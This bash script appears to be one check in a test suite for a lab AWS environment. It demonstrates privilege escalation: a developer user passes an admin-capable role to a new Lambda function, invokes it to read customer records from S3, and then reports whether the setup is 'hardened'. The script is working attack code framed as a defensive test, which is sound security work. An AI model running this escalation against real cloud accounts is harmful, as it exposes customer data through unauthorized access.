#!/usr/bin/env bash
# P6: dev-priya may pass the admin-capable dev-fn-role to a function she creates, then invoke it.
. "$(dirname "$0")/lib.sh"; need_creds
role="arn:aws:iam::$(aws sts get-caller-identity --query Account --output text):role/pathtrace/dev-fn-role"
bucket="$(tf customer_bucket)"
tmp="$(mktemp -d)"; cat > "$tmp/f.py" <<PY
import boto3
def handler(e,c):
    return boto3.client('s3').get_object(Bucket='$bucket',Key='app/customers.csv')['Body'].read(120).decode()
PY
(cd "$tmp" && zip -q f.zip f.py)
as_user dev-priya
fn="pt-p6-$RANDOM"
if aws lambda create-function --function-name "$fn" --runtime python3.12 --handler f.handler \
     --role "$role" --zip-file "fileb://$tmp/f.zip" >/dev/null 2>&1; then
  aws lambda wait function-active --function-name "$fn" 2>/dev/null
  out="$(aws lambda invoke --function-name "$fn" "$tmp/out.json" >/dev/null 2>&1 && cat "$tmp/out.json")"
  aws lambda delete-function --function-name "$fn" >/dev/null 2>&1
  if echo "$out" | grep -qi 'email\|customer\|name'; then pass "escalated via PassRole+Lambda and read customer data"
  else echo "  (invoke blocked: hardened)"; exit 2; fi
else
  echo "  (PassRole/CreateFunction denied: hardened)"; rm -rf "$tmp"; exit 2
fi
rm -rf "$tmp"
